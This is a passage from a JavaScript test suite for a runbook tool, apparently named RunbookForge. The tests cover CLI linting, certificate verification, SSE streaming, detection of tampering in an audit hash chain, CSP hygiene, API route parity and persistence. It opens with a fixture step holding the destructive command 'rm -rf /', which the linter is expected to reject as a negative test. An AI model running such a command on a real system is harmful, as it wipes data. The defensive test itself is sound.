        steps: [{ id: 's1', commandTemplate: 'rm -rf /', blastRadius: 'critical', kind: 'break_glass_mutation' }],
      })
    );
    const badLint = await runCli(['lint', badFile]);
    assert.equal(badLint.code, 2);
    assert.equal(JSON.parse(badLint.stdout).passed, false);

    const certFile = path.join(tmpDir, 'rfap1.json');
    fs.writeFileSync(certFile, JSON.stringify(rfapCert));
    const verifyRes = await runCli(['verify-cert', certFile, '--jwks', `${baseUrl}/.well-known/jwks.json`]);
    assert.equal(verifyRes.code, 0, verifyRes.stderr);
    assert.equal(JSON.parse(verifyRes.stdout).valid, true);
  });

  await t.test('31. Official Async CLI status command returns live workspace metrics', async () => {
    const res = await runCli(['status', '--server', baseUrl, '--api-key', keys.admin]);
    assert.equal(res.code, 0, res.stderr);
    const parsed = JSON.parse(res.stdout);
    assert.equal(parsed.auditChainValid, true);
    assert.ok(parsed.publishedRunbooks >= 5);
  });

  await t.test('32. SSE real-time stream delivers live event frames on state mutation', async () => {
    const controller = new AbortController();
    const ssePromise = fetch(`${baseUrl}/api/stream?api_key=${encodeURIComponent(keys.admin)}`, {
      signal: controller.signal,
    });
    const res = await ssePromise;
    assert.equal(res.status, 200);
    assert.ok(res.headers.get('content-type').includes('text/event-stream'));

    const reader = res.body.getReader();
    const decoder = new TextDecoder();
    const firstChunk = await reader.read();
    assert.ok(decoder.decode(firstChunk.value).includes('connected to RunbookForge'));

    // Trigger event
    await adminClient.runSweep({ cooldownMinutes: 1 });
    const nextChunk = await reader.read();
    const text = decoder.decode(nextChunk.value);
    assert.ok(text.includes('event: sweep.completed'));
    controller.abort();
  });

  await t.test('33. SHA-256 tamper-evident audit hash chain detects single-byte tampering', async () => {
    const okBefore = await adminClient.verifyAuditChain();
    assert.equal(okBefore.valid, true);
    assert.ok(okBefore.total > 15);

    // Temporarily tamper in-memory audit entry and verify detection, then restore
    const target = app.store.state.auditLog[2];
    const origAction = target.action;
    target.action = 'tampered.action';
    const broken = app.store.verifyAuditChain();
    assert.equal(broken.valid, false);
    assert.equal(broken.brokenAt, 2);
    assert.equal(broken.reason, 'ENTRY_HASH_TAMPERED');
    target.action = origAction;
    assert.equal(app.store.verifyAuditChain().valid, true);
  });

  await t.test('34. Strict CSP hygiene: zero inline scripts, zero inline handlers, zero inline styles, zero innerHTML', async () => {
    const htmlRes = await rawFetch(`${baseUrl}/`);
    assert.equal(htmlRes.status, 200);
    const csp = htmlRes.headers.get('content-security-policy') || '';
    assert.ok(csp.includes("script-src 'self'"));
    assert.ok(csp.includes("style-src 'self'"));

    const htmlFiles = ['index.html', 'portal.html'];
    for (const f of htmlFiles) {
      const content = fs.readFileSync(path.join(PRODUCT_ROOT, 'public', f), 'utf8');
      assert.ok(!/\bon[a-z]+\s*=/i.test(content), `Inline event handler found in ${f}`);
      assert.ok(!/\bstyle\s*=/i.test(content), `Inline style attribute found in ${f}`);
      assert.ok(!/<script(?![^>]*\bsrc=)[^>]*>/i.test(content), `Inline <script> block found in ${f}`);
    }

    const jsFiles = ['app.js', 'portal.js', 'widget.js'];
    for (const f of jsFiles) {
      const content = fs.readFileSync(path.join(PRODUCT_ROOT, 'public', f), 'utf8');
      assert.ok(!/\.innerHTML\b/.test(content), `innerHTML usage found in ${f}`);
      assert.ok(!/\beval\s*\(/.test(content), `eval() usage found in ${f}`);
    }
  });

  await t.test('35. 100% UI-to-API route parity check across public/app.js and public/portal.js', async () => {
    const serverSrc = fs.readFileSync(path.join(PRODUCT_ROOT, 'src', 'server.js'), 'utf8');
    const uiSrc = [
      fs.readFileSync(path.join(PRODUCT_ROOT, 'public', 'app.js'), 'utf8'),
      fs.readFileSync(path.join(PRODUCT_ROOT, 'public', 'portal.js'), 'utf8'),
    ].join('\n');

    const staticApiPaths = new Set();
    const re = /['"`](\/api\/[a-z0-9/_.-]+)(?:\?[^'"`]*)?['"`]/gi;
    let m;
    while ((m = re.exec(uiSrc)) !== null) {
      staticApiPaths.add(m[1]);
    }
    assert.ok(staticApiPaths.size >= 15, 'Expected at least 15 static /api routes referenced in UI');
    for (const p of staticApiPaths) {
      assert.ok(serverSrc.includes(p), `UI references route '${p}' not found in src/server.js`);
    }
  });

  await t.test('36. Atomic disk persistence & clean reload preserves audit chain, certs & vault documents', async () => {
    app.store.save();
    const reloadedApp = createApp({ dataFile, seedDemo: false });
    try {
      const check = reloadedApp.store.verifyAuditChain();
      assert.equal(check.valid, true);
      assert.equal(check.total, app.store.state.auditLog.length);
      assert.equal(reloadedApp.store.state.runbooks.length, app.store.state.runbooks.length);
      assert.equal(reloadedApp.store.state.certificates.length, app.store.state.certificates.length);
      assert.equal(reloadedApp.store.state.vaultDocuments.length, app.store.state.vaultDocuments.length);
    } finally {
      await reloadedApp.close();
    }
  });
});
